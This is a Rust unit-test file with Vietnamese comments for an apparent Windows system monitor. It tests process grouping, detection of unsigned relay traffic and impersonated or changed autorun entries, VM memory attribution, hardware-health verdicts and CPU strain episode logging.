    // Ứng dụng nhỏ không ký thì DLL của nó không ký là bình thường. Chưa kiểm tra xong thì chưa nói gì.
    for (name, exe, dll) in [
        ("cùng không ký", sig(None, false), sig(None, false)),
        ("DLL có ký", sig(Valid, false), sig(Valid, false)),
        ("DLL chưa kiểm tra", sig(Valid, false), Option::None),
        ("không kiểm tra nổi", sig(Valid, false), sig(Unknown, false)),
    ] {
        assert!(!with(exe, dll).contains("sideload"), "{name}");
    }
}

#[test]
fn swapped_process() {
    let mut p = Proc { system: true, ..named(50, r"C:\Windows\System32\notepad.exe", sig(Valid, true)) };
    let mut m = Machine4::new();
    m.step(4, &[(&p, 1.0)]);
    assert_eq!(m.risk(50), "");
    p.swapped = true;
    m.step(4, &[(&p, 1.0)]);
    assert_eq!(m.risk(50), "swapped");
}

#[test]
fn steady_traffic() {
    let feed = |m: &mut Machine4, p: &mut Proc, times: usize, rate: u64| {
        for _ in 0..times {
            p.net += 2 * rate;
            m.step(1, &[(p, 1.0)]);
        }
        m.risk(p.id.pid)
    };
    let loose = || named(50, r"C:\x\agent.exe", sig(None, false));
    let (mut m, mut p) = (Machine4::new(), loose());
    assert_eq!(feed(&mut m, &mut p, 8 * MIN, 50 << 10), "unsigned", "tải vài phút là chuyện thường");
    assert_eq!(feed(&mut m, &mut p, 4 * MIN, 50 << 10), "unsigned relay");
    let r = &m.st.rows[0];
    assert!((r.net as i64 - (50 << 10)).abs() <= 1 && level(&r.risk) == Level::Calm, "{} byte mỗi giây", r.net);
    let seen = Proc { window: "Đang tải phim".into(), ..loose() };
    for (name, mut p, rate) in
        [("đồng bộ có ký", named(51, r"C:\x\sync.exe", sig(Valid, false)), 50 << 10), ("có cửa sổ", seen, 50 << 10), ("lưu lượng nhỏ", loose(), 2 << 10)]
    {
        assert!(!feed(&mut Machine4::new(), &mut p, 15 * MIN, rate).contains("relay"), "{name}");
    }
}

#[test]
fn sent_and_received() {
    let mut p = Proc { flow: Some((9 << 20, 5 << 20)), ..named(60, r"C:\x\agent.exe", sig(None, false)) };
    let mut m = Machine4::new();
    let go = |m: &mut Machine4, p: &mut Proc, times: usize, up: u64, down: u64| {
        for _ in 0..times {
            p.net += 2 * (up + down);
            p.flow = p.flow.map(|f| (f.0 + 2 * up, f.1 + 2 * down));
            m.step(1, &[(p, 1.0)]);
        }
        (m.st.rows[0].flow, m.risk(p.id.pid))
    };
    m.step(1, &[(&p, 1.0)]);
    assert_eq!(m.st.rows[0].flow, Some((0, 0)), "số đã đếm từ trước khi bật không phải là tốc độ");
    let near = |f: Option<(u64, u64)>, up: u64, down: u64| f.is_some_and(|f| f.0.abs_diff(up) <= 1 && f.1.abs_diff(down) <= 1);
    let (f, r) = go(&mut m, &mut p, 12 * MIN, 48 << 10, 50 << 10);
    assert!(near(f, 48 << 10, 50 << 10), "{f:?}");
    assert_eq!(r, "unsigned resell", "hai dấu hiệu nói cùng một chuyện thì chỉ tính cái rõ hơn");
    assert_eq!(level(&m.st.rows[0].risk), Level::Warn);
    p.flow = Option::None;
    assert_eq!(go(&mut m, &mut p, 12 * MIN, 48 << 10, 50 << 10), (Option::None, "unsigned relay".into()), "tắt rồi thì không kết luận từ số cũ");

    let seller = || named(61, r"C:\x\seller.exe", sig(Valid, false));
    for (name, p, up, down, want) in [
        ("có chữ ký thì chỉ nêu ra", seller(), 48 << 10, 50 << 10, "resell"),
        ("tải về", seller(), 3 << 10, 90 << 10, ""),
        ("tải lên", seller(), 90 << 10, 3 << 10, ""),
        ("quá ít", seller(), 2 << 10, 2 << 10, ""),
        ("đang có cửa sổ", Proc { window: "Gọi video".into(), ..seller() }, 90 << 10, 90 << 10, ""),
        ("của Microsoft", named(61, r"C:\x\ms.exe", sig(Valid, true)), 90 << 10, 90 << 10, ""),
    ] {
        let (mut m, mut p) = (Machine4::new(), Proc { flow: Some((0, 0)), ..p });
        assert_eq!(go(&mut m, &mut p, 15 * MIN, up, down).1, want, "{name}");
        assert_eq!(level(&m.st.rows[0].risk), Level::Calm, "{name}");
    }
}

// ---- Nhóm chương trình ----

fn add(t: &mut Vec<Proc>, pid: u32, parent: u32, at: u64, name: &str, edit: impl Fn(&mut Proc)) {
    let system = among(STARTERS, name);
    let path = if system { format!(r"C:\Windows\{name}") } else { format!(r"C:\Program Files\{name}\{name}") };
    let id = Id { pid, start: at * SECOND as u64 };
    let mut p = Proc { id, parent, name: name.into(), path: path.into(), system, file: Some(file(Valid, name, false)), ..Default::default() };
    edit(&mut p);
    t.push(p);
}

fn keep(_: &mut Proc) {}

/// Máy có màn hình nền mở lúc giây 100.
fn desktop() -> Vec<Proc> {
    let mut t = Vec::new();
    add(&mut t, 850, 1, 10, "services.exe", keep);
    add(&mut t, 1000, 850, 11, "svchost.exe", |p| p.services = "Schedule, Themes".into());
    add(&mut t, 1040, 850, 12, "svchost.exe", |p| p.services = "DcomLaunch".into());
    add(&mut t, 3100, 1, 100, "explorer.exe", keep);
    t
}

fn rows_of(e: &mut Engine, n: i64, list: &[Proc]) -> HashMap<u32, Row> {
    e.feed(&sample(n, 0, list.to_vec())).rows.into_iter().map(|r| (r.id.pid, r)).collect()
}

#[test]
fn family_follows_who_opened_it() {
    let mut d = desktop();
    for (pid, parent, at, name) in [
        (10, 3100, 110, "chat.exe"),
        (11, 10, 111, "helper.exe"),
        (12, 11, 900, "powershell.exe"),
        (20, 3100, 5000, "editor.exe"),
        (30, 850, 13, "database.exe"),
        (40, 1000, 200, "updater.exe"),
        (50, 1040, 200, "store.exe"),
        (60, 9999, 300, "orphan.exe"),
    ] {
        add(&mut d, pid, parent, at, name, keep);
    }
    let got = rows_of(&mut engine(), 100, &d);
    for (pid, root, by) in [
        (10, 10, By::Logon),
        (11, 10, By::Logon),
        (12, 10, By::Logon),
        (20, 20, By::You),
        (30, 30, By::Service),
        (40, 40, By::Task),
        (50, 50, By::Windows),
        (60, 60, By::Gone),
    ] {
        assert_eq!((got[&pid].root.pid, got[&pid].by), (root, by), "PID {pid}");
    }
}

#[test]
fn family_survives_its_launcher() {
    let (mut e, mut d) = (engine(), desktop());
    add(&mut d, 10, 3100, 500, "launcher.exe", keep);
    add(&mut d, 11, 10, 501, "game.exe", keep);
    add(&mut d, 12, 11, 502, "overlay.exe", keep);
    let root = rows_of(&mut e, 100, &d)[&12].root;
    d.remove(4); // trình khởi chạy thoát
    let got = rows_of(&mut e, 102, &d);
    assert!(got[&11].root == root && got[&12].root == root && got[&12].by == By::You, "nhóm phải còn nguyên khi trình khởi chạy đã thoát");
}

#[test]
fn fake_explorer_owns_what_it_opens() {
    let mut d = desktop();
    add(&mut d, 10, 3100, 500, "explorer.exe", |p| (p.system, p.path) = (false, r"C:\Users\An\explorer.exe".into()));
    add(&mut d, 11, 10, 501, "miner.exe", keep);
    let got = rows_of(&mut engine(), 100, &d);
    assert_eq!(got[&11].root, got[&10].root, "file giả tên explorer.exe phải đứng chung nhóm với thứ nó mở");
}

#[test]
fn reused_parent_is_not_family() {
    let mut d = desktop();
    add(&mut d, 10, 3100, 900, "new.exe", keep);
    add(&mut d, 11, 10, 200, "old.exe", keep);
    let got = rows_of(&mut engine(), 100, &d);
    assert_ne!(got[&11].root, got[&10].root, "chương trình sinh ra sau không thể là chủ của chương trình có trước");
}

#[test]
fn same_program_joins_but_hosts_do_not() {
    let mut d = desktop();
    add(&mut d, 10, 3100, 500, "notes.exe", keep);
    add(&mut d, 11, 3100, 800, "notes.exe", keep);
    add(&mut d, 20, 3100, 500, "cmd.exe", keep);
    add(&mut d, 21, 3100, 800, "cmd.exe", keep);
    add(&mut d, 30, 3100, 500, "suite.exe", keep);
    add(&mut d, 31, 9999, 501, "suite.exe", |p| (p.name, p.path) = ("sync.exe".into(), r"C:\Program Files\suite.exe\sub\sync.exe".into()));
    add(&mut d, 32, 9999, 501, "evil.exe", |p| (p.file, p.path) = (sig(None, false), r"C:\Program Files\suite.exe\evil.exe".into()));
    add(&mut d, 40, 9999, 600, "a.exe", |p| p.path = r"C:\x.exe".into());
    add(&mut d, 41, 9999, 600, "b.exe", |p| p.path = r"C:\y.exe".into());
    let got = rows_of(&mut engine(), 100, &d);
    let joined = |a, b| got[&a].root == got[&b].root;
    assert_eq!(
        [joined(10, 11), joined(20, 21), joined(30, 31), joined(30, 32), joined(40, 41)],
        [true, false, true, false, false],
        "cùng file, cửa sổ dòng lệnh, phần phụ, file không ký, cạnh gốc ổ"
    );
}

#[test]
fn task_host_is_recognised_late() {
    let (mut e, mut d) = (engine(), desktop());
    add(&mut d, 40, 1000, 200, "updater.exe", keep);
    let names = std::mem::take(&mut d[1].services); // tên dịch vụ bên trong được đọc ở luồng nền
    rows_of(&mut e, 100, &d);
    d[1].services = names;
    assert_eq!(rows_of(&mut e, 102, &d)[&40].by, By::Task);
}

// ---- Kiểm tra máy ----

/// Trạng thái đã đo đủ lâu, mỗi dòng là một nhóm riêng nếu không ghi root.
fn state(rows: Vec<Row>) -> State {
    let mut st = State { machine: Machine { mem_total: 16 << 30, ..Default::default() }, ..Default::default() };
    for (i, mut r) in rows.into_iter().enumerate() {
        if r.id.pid == 0 {
            r.id = Id { pid: 100 + i as u32, start: i as u64 + 1 };
        }
        if r.root.pid == 0 {
            r.root = r.id;
        }
        st.usage.push(Usage { cpu: r.cpu, gpu: r.gpu, span: USAGE_OVER, ..Default::default() });
        st.rows.push(r);
    }
    st
}

fn id(n: u32) -> Id {
    Id { pid: n, start: n as u64 }
}

fn row(name: &str, cat: Cat) -> Row {
    Row { name: name.into(), cat, ..Default::default() }
}

#[test]
fn heavy_is_judged_by_group_and_average() {
    let mut st = state(vec![
        Row { id: id(1), cpu: 3.0, window: "Trang chủ".into(), ..row("web.exe", Cat::App) },
        Row { id: id(2), cpu: 3.0, root: id(1), ..row("web.exe", Cat::App) },
        Row { cpu: 4.0, ..row("light.exe", Cat::App) },
        Row { mem: 3 << 30, ..row("sync.exe", Cat::Background) },
        Row { cpu: 9.0, locked: true, ..row("dwm.exe", Cat::Core) },
        Row { path: "x".into(), cpu: 30.0, window: "Cửa sổ".into(), ..row("odd.exe", Cat::Unknown) },
        Row { mem: 4 << 30, ..row("vmmemWSL", Cat::Unknown) }, // vmwp.exe đã thoát nhưng RAM chưa được trả lại
        Row { mem: 4 << 30, ..row("la.exe", Cat::Unknown) },
    ]);
    let got: HashMap<u32, &str> = check(&st, &[], &[]).heavy.iter().map(|h| (h.root.pid, h.say)).collect();
    assert_eq!(got, HashMap::from([(1, "yours"), (103, "idle"), (104, "core"), (105, "unknown"), (106, "wsl"), (107, "blank")]));
    st.usage.iter_mut().for_each(|u| u.span = 5000);
    assert!(check(&st, &[], &[]).heavy.is_empty(), "mới đo 5 giây thì chưa được kết luận");
}

fn running(name: &str, cat: Cat, pid: u32) -> Service {
    Service { name: name.into(), display: name.into(), state: "running", start: "auto", cat, pid, file: Some(file(Valid, "x", false)), ..Default::default() }
}

#[test]
fn spare_never_suggests_what_protects_the_machine() {
    let st = state(vec![
        Row { id: id(9), mem: 900 << 20, cpu: 2.0, services: "Database".into(), ..row("db.exe", Cat::App) },
        Row { id: id(10), mem: 50 << 20, locked: true, services: "DiagTrack, Themes, Dhcp".into(), ..row("svchost.exe", Cat::Core) },
    ]);
    let list = [
        running("Database", Cat::App, 9),
        running("DiagTrack", Cat::Windows, 10),
        running("Themes", Cat::Windows, 10),
        running("Dhcp", Cat::Core, 10),
        running("Antivirus", Cat::Security, 0),
        running("Mystery", Cat::Unknown, 0),
        running("AnyDesk", Cat::Remote, 0),
        running("New", Cat::Pending, 0),
        Service { state: "stopped", ..running("Stopped", Cat::App, 0) },
        Service { protected: true, ..running("Guarded", Cat::App, 0) },
        Service { risk: Some(Arc::new(Risk { level: Level::Warn, ..Default::default() })), ..running("Odd", Cat::App, 0) },
    ];
    let got = check(&st, &list, &[]).spare;
    assert_eq!(got.iter().map(|x| &*x.name).collect::<Vec<_>>(), ["Database", "DiagTrack"]);
    assert!(got[0].mem == 900 << 20 && got[1].shared == 2 && got[1].mem == 0, "dịch vụ nằm chung tiến trình không được nhận hết RAM của tiến trình đó");
}

#[test]
fn spare_startup_finds_the_real_app() {
    const DIR: &str = r"C:\Users\An\AppData\Local\Chat\";
    let f = FileInfo { title: "Chat".into(), ..(*file(Valid, "Hãng C", false)).clone() };
    let f = Arc::new(f);
    let st = state(vec![
        Row { path: format!(r"{DIR}app-1\Chat.exe").into(), signer: "Hãng C".into(), mem: 400 << 20, ..row("Chat.exe", Cat::App) },
        Row { path: format!(r"{DIR}app-1\Fake.exe").into(), mem: 1 << 30, ..row("Chat.exe", Cat::Unknown) },
        Row { path: r"E:\S-ware\S-ware.exe".into(), locked: true, ..row("S-ware.exe", Cat::App) },
    ]);
    let item = |id: &str, path: &str, enabled| Startup {
        id: id.into(),
        name: id.into(),
        path: path.into(),
        from: "user",
        enabled,
        cat: Cat::App,
        file: Some(f.clone()),
        ..Default::default()
    };
    let up = format!("{DIR}Update.exe");
    let got = check(
        &st,
        &[],
        &[
            item("chat", &up, true),
            item("không chạy", r"C:\Program Files\Khac\k.exe", true),
            item("chính mình", r"E:\S-ware\S-ware.exe", true),
            item("tắt", &up, false),
        ],
    )
    .spare;
    assert!(got.len() == 1 && &*got[0].id == "chat" && got[0].mem == 400 << 20 && got[0].root.unwrap().pid == 100, "{got:?}");
}

#[test]
fn usage_forgets_slowly_but_not_forever() {
    let mut u = Usage::default();
    checkup::add(&mut u, 2000, 100.0, 0.0, 0.0, 0.0);
    (0..4).for_each(|_| checkup::add(&mut u, 2000, 0.0, 0.0, 0.0, 0.0));
    assert!(near(u.cpu, 20.0), "mới đo 10 giây thì phải là trung bình cộng, được {}", u.cpu);
    (0..600).for_each(|_| checkup::add(&mut u, 2000, 0.0, 0.0, 0.0, 0.0));
    assert!(u.cpu <= 0.1, "nghỉ 20 phút phải về gần 0, còn {}", u.cpu);
}

#[test]
fn spare_service_counts_only_what_it_would_free() {
    let svc = |pid, name: &str, mem: u64, services: &str| Row { id: id(pid), mem: mem << 20, services: services.into(), ..row(name, Cat::App) };
    let st = state(vec![
        svc(1, "gsvc.exe", 60, "Game"),
        Row { root: id(1), ..svc(2, "gnet.exe", 20, "GameNet") },
        svc(3, "tiny.exe", 1, "Tiny"),
        svc(4, "chat-svc.exe", 30, "Chat"),
        Row { root: id(4), window: "Trò chuyện".into(), ..svc(5, "chat.exe", 1024, "") },
    ]);
    let got =
        check(&st, &[running("Game", Cat::App, 1), running("GameNet", Cat::App, 2), running("Tiny", Cat::App, 3), running("Chat", Cat::App, 4)], &[]).spare;
    assert!(got.len() == 2 && &*got[0].id == "Game" && got[0].mem == 60 << 20 && got[1].mem == 20 << 20, "{got:?}");
}

#[test]
fn heavy_virtual_machine() {
    let st = state(vec![
        Row { id: id(1), system: true, microsoft: true, ..row("vmcompute.exe", Cat::Windows) },
        Row { id: id(2), root: id(1), system: true, mem: 8 << 30, ..row("vmmem", Cat::Windows) },
        Row { path: r"C:\Temp\vmmemWSL".into(), mem: 8 << 30, ..row("vmmemWSL", Cat::Unknown) },
        Row { path: r"C:\Temp\vmmem.exe".into(), mem: 8 << 30, ..row("vmmem.exe", Cat::Unknown) },
    ]);
    let heavy = check(&st, &[], &[]).heavy;
    assert_eq!(heavy.len(), 3);
    for h in heavy {
        assert_eq!(h.say, if h.root == id(1) { "vm" } else { "unknown" }, "{}", h.root);
    }
}

#[test]
fn virtual_machine_names_its_user() {
    let ms = |n, name, root| Row { id: id(n), root: id(root), path: "x".into(), microsoft: true, ..row(name, Cat::App) };
    // Đúng như trên máy thật: vmmemWSL không có file nên không có chữ ký, và chưa bao giờ được xét xong.
    let mut st = state(vec![
        Row { system: true, cat: Cat::Windows, ..ms(1, "vmcompute.exe", 1) },
        Row { system: true, cat: Cat::Windows, parent: Some(id(1)), ..ms(2, "vmwp.exe", 1) },
        Row { id: id(3), root: id(1), parent: Some(id(2)), mem: 8 << 30, ..row("vmmemWSL", Cat::Pending) },
        Row { microsoft: false, ..ms(4, "Docker Desktop.exe", 4) },
        ms(5, "wsl.exe", 4),
        ms(6, "wsl.exe", 4),
        Row { microsoft: false, cat: Cat::Unknown, ..ms(7, "wsl.exe", 7) },      // mượn tên
        Row { id: id(8), parent: Some(id(7)), ..row("vmmemWSL", Cat::Pending) }, // không do Windows mở
        Row { id: id(9), parent: Some(id(2)), path: "x".into(), ..row("vmmemWSL", Cat::Unknown) }, // có file, nên không phải máy ảo
    ]);
    vm_users(&mut st.rows);
    let got = check(&st, &[], &[]).heavy;
    assert!(got.len() == 1 && got[0].say == "wsl" && got[0].users == [id(4)], "phải chỉ ra đúng Docker, một lần: {got:?}");
    assert_eq!(st.rows[2].cat, Cat::Windows);
    assert!(st.rows[7..].iter().all(|r| r.vm_for.is_empty() && r.cat != Cat::Windows), "kẻ mượn tên được coi là máy ảo của Windows");
    (st.rows[4].microsoft, st.rows[5].microsoft) = (false, false);
    vm_users(&mut st.rows);
    let got = check(&st, &[], &[]).heavy;
    assert!(got.len() == 1 && got[0].users.is_empty(), "không có bằng chứng thì không được đoán");
}

// ---- Mục tự chạy ----

#[test]
fn fresh_autoruns() {
    let mark = |kind, id: &str, path: &str, signer: &str, cat| {
        let f = file(if signer.is_empty() { None } else { Valid }, signer, false);
        Autorun { kind, id: id.into(), cat, ..Default::default() }.fill(&path.into(), path, false, Some(&f))
    };
    let at = 1_800_000_000_000;
    let seen = |a: &Autorun, gone| (a.key(), Seen { mark: a.mark.clone(), signer: a.signer.to_string(), gone });
    let steam = mark("startup", "user|Steam", r"C:\Steam\steam.exe", "Valve", Cat::App);
    let one = mark("task", r"\OneDrive", r"C:\O\o.exe", "Microsoft Corporation", Cat::App);
    let before = HashMap::from([
        seen(&mark("startup", "user|Zalo", r"C:\Zalo\Zalo.exe", "VNG", Cat::App), 0),
        seen(&mark("service", "GoogleUpdaterService150.0.1", r"C:\G\150.0.1\updater.exe", "Google LLC", Cat::Background), 0),
        seen(&mark("service", "CDPUserSvc_7bb6b", r"C:\Windows\a.dll", "Microsoft Windows", Cat::Windows), 0),
        seen(&mark("startup", "user|Nho", r"C:\Nho\nho.exe", "", Cat::Unknown), 0),
        seen(&steam, at - 86_400_000),
        seen(&one, at - 60_000),
    ]);
    for (why, a, new) in [
        ("không đổi gì", mark("startup", "user|Zalo", r"c:\zalo\ZALO.exe", "VNG", Cat::App), false),
        ("chương trình mới", mark("startup", "user|Ads", r"C:\Ads\ads.exe", "Ads Ltd", Cat::App), true),
        ("chưa rõ nguồn gốc", mark("task", r"\Updater", r"C:\Temp\u.exe", "", Cat::Unknown), true),
        ("bản cập nhật đổi số trong tên", mark("service", "GoogleUpdaterService151.0.7", r"C:\G\151.0.7\updater.exe", "Google LLC", Cat::Background), false),
        ("mượn tên của trình cập nhật", mark("service", "GoogleUpdaterService152.0.1", r"C:\Temp\updater.exe", "", Cat::Unknown), true),
        ("giữ tên cũ, đổi sang file không ký", mark("startup", "user|Zalo", r"C:\Temp\z.exe", "", Cat::Unknown), true),
        ("giữ tên cũ, đổi sang file của người khác", mark("startup", "user|Zalo", r"C:\X\z.exe", "Khác", Cat::App), true),
        ("file không ký đổi chỗ", mark("startup", "user|Nho", r"C:\Nho2\nho.exe", "", Cat::Unknown), true),
        ("tự bật lại sau khi bị tắt", steam, true),
        ("xóa rồi tạo lại lúc cập nhật", one, false),
        ("dịch vụ theo phiên đăng nhập", mark("service", "CDPUserSvc_9ff12", r"C:\Windows\a.dll", "Microsoft Windows", Cat::Windows), false),
    ] {
        assert_eq!(fresh(&[a], &before, at).len() == 1, new, "{why}");
    }
}

#[test]
fn autorun_counts_only_what_runs_by_itself() {
    assert!(of_startup(&Startup { id: "user|A".into(), ..Default::default() }).is_none(), "mục đã tắt không tự chạy");
    assert!(of_service(&Service { name: "A".into(), start: "manual", ..Default::default() }).is_none(), "dịch vụ thủ công không tự chạy");
    assert!(of_task(&Task { path: r"\A".into(), enabled: true, ..Default::default() }).is_none(), "tác vụ không có lịch thì không tự chạy");
    let ps =
        |cmd: &str| of_startup(&Startup { path: r"C:\Windows\powershell.exe".into(), command: cmd.into(), inline: true, enabled: true, ..Default::default() });
    let store = |path: &str| of_startup(&Startup { path: path.into(), command: "A_x!T".into(), from: "store", enabled: true, ..Default::default() }).unwrap();
    let (old, new) = (store(r"C:\WindowsApps\A_1.0_x64__x\a.exe"), store(r"C:\WindowsApps\A_1.1_x64__x\a.exe"));
    assert!(old.mark == new.mark && old.path != new.path, "ứng dụng Store tự cập nhật mà bị coi là mục mới");
    assert_ne!(ps("powershell a").unwrap().mark, ps("powershell b").unwrap().mark, "lệnh viết thẳng đổi nội dung mà không nhận ra");
}

// ---- Chơi game, phần cứng, nhật ký ----

#[test]
fn sleeping_programs() {
    let r = |n: u32, root: u32, name: &str, cat| Row {
        id: id(n),
        root: id(root),
        path: format!(r"C:\{name}").into(),
        user: "An".into(),
        mem: 10,
        ..row(name, cat)
    };
    let got = game::sleepers(&[
        r(1, 1, "dongbo.exe", Cat::App),
        r(2, 1, "phu.exe", Cat::Background),
        Row { window: "Game".into(), ..r(3, 3, "game.exe", Cat::App) },
        r(4, 4, "UniKeyNT.exe", Cat::App),
        r(5, 5, "steam.exe", Cat::App),
        r(6, 6, "MsMpEng.exe", Cat::Security),
        r(7, 7, "explorer.exe", Cat::Windows),
        Row { user: "NETWORK SERVICE".into(), ..r(8, 8, "mysqld.exe", Cat::App) },
        Row { elevated: true, ..r(9, 9, "cao.exe", Cat::App) },
        Row { suspended: true, ..r(10, 10, "dung.exe", Cat::App) },
        r(11, 11, "anydesk.exe", Cat::Remote),
        Row { locked: true, ..r(12, 12, "S-ware.exe", Cat::Unknown) },
        // Một tiến trình con không được đụng tới thì cả nhóm được để yên.
        r(13, 13, "me.exe", Cat::App),
        Row { window: "Đang mở".into(), ..r(14, 13, "con.exe", Cat::App) },
    ]);
    assert!(got.len() == 1 && &*got[0].path == r"C:\dongbo.exe" && got[0].ids.len() == 2 && got[0].mem == 20, "{got:?}");
}

#[test]
fn hardware_health() {
    let disk = |reported, wear| Part { kind: "disk", reported, wear, ..Default::default() };
    let battery = |design, full| Part { kind: "battery", design, full, ..Default::default() };
    let ram = || Part { kind: "ram", ..Default::default() };
    for (name, p, faults, want) in [
        ("ổ đang hỏng", disk("bad", Option::None), &[][..], "bad failing"),
        ("ổ tự khóa ghi", Part { critical: 8, ..disk("good", Some(40)) }, &[], "bad readonly"),
        ("ổ hết vùng dự phòng", Part { spare: Some(4), spare_min: 10, ..disk("", Some(99)) }, &[], "bad spare worn"),
        ("ổ mòn", Part { spare: Some(100), spare_min: 10, ..disk("", Some(105)) }, &[], "warn worn"),
        ("ổ có lỗi đọc", Part { errors: 2, ..disk("good", Some(3)) }, &[], "warn errors"),
        ("ổ cơ quá nóng", Part { media: "hdd", temp: 62.0, ..disk("good", Option::None) }, &[], "warn hot"),
        ("ổ SSD ấm khi chép file", Part { media: "ssd", temp: 68.0, ..disk("good", Option::None) }, &[], "good"),
        ("ổ tốt", Part { spare: Some(100), spare_min: 5, temp: 43.0, ..disk("good", Some(59)) }, &[], "good"),
        ("ổ còn 32% tuổi thọ", Part { left: 2000, ..disk("good", Some(68)) }, &[], "watch used"),
        ("ổ mới dùng nhưng bị ghi quá nhiều", Part { left: 200, ..disk("good", Some(20)) }, &[], "watch soon"),
        ("ổ mòn vừa mà có lỗi đọc", Part { errors: 1, ..disk("good", Some(68)) }, &[], "warn errors used"),
        ("ổ không có số liệu", disk("", Option::None), &[], "unknown"),
        ("pin chai", battery(50000, 30000), &[], "warn tired"),
        ("pin hỏng", battery(50000, 15000), &[], "bad dead"),
        ("pin tốt", battery(50000, 51000), &[], "good"),
        ("pin không báo dung lượng", battery(0, 0), &[], "unknown"),
        ("RAM có lỗi", ram(), &[("memory", 1)], "warn memory"),
        ("RAM không thấy lỗi", ram(), &[("memory", 0), ("whea", 5)], "good"),
        ("RAM không đọc được lỗi", ram(), &[], "unknown"),
        ("card hay treo", Part { kind: "gpu", temp: 50.0, ..Default::default() }, &[("display", 3)], "warn resets"),
        ("card treo một lần", Part { kind: "gpu", temp: 83.0, ..Default::default() }, &[("display", 1)], "good"),
    ] {
        let mut h = Health { parts: vec![p], ..Default::default() };
        h.parts.extend(faults.iter().map(|(id, count)| Part { kind: "faults", id: id.to_string(), count: *count, ..Default::default() }));
        health_of(&mut h);
        let got = [&[h.parts[0].state], &h.parts[0].why[..]].concat().join(" ");
        assert_eq!(got, want, "{name}");
    }
}

#[test]
fn lifespan_estimate() {
    const GB: u64 = 1_000_000_000;
    let now = 1_800_000_000_000;
    let ago = |days: i64, written: u64| Reading { at: now - days * 86_400_000, written: written * GB, wear: 0 };
    let ssd = |wear| Part { kind: "disk", wear, written: 50_000 * GB, hours: 10000, ..Default::default() };
    for (why, wear, past, want) in [
        // 50 TB đã ghi là một nửa tuổi thọ, nên còn 50 TB. Mỗi ngày 50 GB thì còn 1000 ngày.
        ("đủ số liệu", 50, vec![ago(20, 49_000), ago(1, 49_990)], (50 * GB, 20, 1000, 10000)),
        ("chỉ tính 30 ngày gần nhất", 50, vec![ago(80, 1), ago(10, 49_500)], (50 * GB, 10, 1000, 10000)),
        ("mới theo dõi 3 ngày", 50, vec![ago(3, 49_900)], (0, 3, 0, 10000)),
        ("mới hao 1%, chưa nói được gì", 1, vec![ago(20, 49_000)], (50 * GB, 20, 0, 0)),
        ("đã hết tuổi thọ", 104, vec![ago(20, 49_000)], (50 * GB, 20, 0, 0)),
        ("ổ khác cùng tên, số đã ghi lớn hơn", 50, vec![ago(20, 90_000)], (0, 0, 0, 10000)),
        ("không ghi gì", 50, vec![ago(20, 50_000)], (0, 20, 0, 10000)),
    ] {
        let mut p = ssd(Some(wear));
        lifespan(&mut p, &past, now);
        assert_eq!((p.daily, p.days, p.left, p.left_on), want, "{why}");
    }
    let mut p = ssd(Option::None);
    lifespan(&mut p, &[ago(20, 0)], now);
    assert!(p.left == 0 && p.daily == 0, "ổ không cho biết độ hao thì không được đoán");
}

/// Chạy phần nhật ký với mức CPU cho sẵn ở mỗi nhịp 5 giây và gom các đợt đã báo.
fn strained(e: &mut Engine, at: i64, cpu: &[f64]) -> Vec<Episode> {
    let mut out = Vec::new();
    for (i, v) in cpu.iter().enumerate() {
        e.cpu = *v;
        let r = |n, root, name: &str, cpu| Row { id: id(n), root: id(root), cpu, ..row(name, Cat::App) };
        let rows = vec![r(1, 1, "game.exe", v * 0.8), r(2, 1, "phu.exe", v * 0.1), r(3, 3, "nhe.exe", 0.2)];
        let mut st = State { now: Arc::new(Point { cpu: *v, mem: 50.0, ..Default::default() }), rows, ..Default::default() };
        e.slow(at + i as i64 * 5000, &mut st);
        out.append(&mut st.slow);
    }
    out
}

const AT: i64 = 1_800_000_000_000;

#[test]
fn slow_episode() {
    let cpu = [&[95.0; 10][..], &[99.0, 75.0, 60.0], &[20.0; 6]].concat();
    let got = strained(&mut engine(), AT, &cpu);
    assert!(
        got.len() == 2 && got[0].live && !got[1].live && got[0].start == AT && got[1].start == AT,
        "phải có lúc bắt đầu và lúc kết thúc của cùng một đợt: {got:?}"
    );
    assert!(got[1].peak == 99.0 && got[1].end == AT + 55_000, "đỉnh hoặc lúc kết thúc sai: {:?}", got[1]);
    let top = &got[1].top;
    assert!(top.len() == 1 && top[0].name == "game.exe" && top[0].value >= 80.0, "phải gộp cả nhóm và bỏ thứ không đáng kể: {top:?}");
}

#[test]
fn slow_ignores_short_and_sleep() {
    assert!(strained(&mut engine(), AT, &[&[99.0; 4][..], &[10.0; 10]].concat()).is_empty(), "mở một ứng dụng làm bận 20 giây là chuyện thường");
    // Dao động quanh ngưỡng thì vẫn là một đợt.
    let wave = [90.0, 90.0, 60.0, 90.0, 90.0, 75.0, 90.0, 90.0, 90.0, 20.0, 20.0, 20.0, 20.0, 20.0];
    assert_eq!(strained(&mut engine(), AT, &wave).len(), 2, "một đợt bị tách thành nhiều đợt");
    let mut e = engine();
    let first = strained(&mut e, AT, &[95.0; 10]);
    let after = strained(&mut e, AT + 8 * 3_600_000, &[95.0; 3]);
    assert!(first.len() == 1 && after.len() == 1 && !after[0].live && after[0].end - after[0].start <= 60_000, "máy ngủ 8 giờ không phải là nặng 8 giờ");
}

#[test]
fn slow_saves_long_episode() {
    assert_eq!(strained(&mut engine(), AT, &[95.0; 12 * 11]).len(), 3, "11 phút phải ghi lúc đầu và mỗi 5 phút");
}

#[test]
fn face_of_group() {
    let r = |n, root, name: &str, title: &str, signer: &str, window: &str| Row {
        id: id(n),
        root: id(root),
        title: title.into(),
        signer: signer.into(),
        window: window.into(),
        ..row(name, Cat::App)
    };
    let rows = [
        r(1, 1, "Docker Desktop.exe", "Docker Desktop Launcher", "Docker Inc", ""),
        r(2, 1, "Docker Desktop.exe", "Docker Desktop", "Docker Inc", ""),
        r(3, 1, "la.exe", "", "", "Ngân hàng"),
        r(4, 4, "svc.exe", "Service", "A", ""),
        r(5, 4, "app.exe", "App", "A", "App"),
    ];
    let got = slow::faces(&rows);
    assert_eq!((&**slow::called(got[&id(1)]), &**slow::called(got[&id(4)])), ("Docker Desktop", "App"));
}
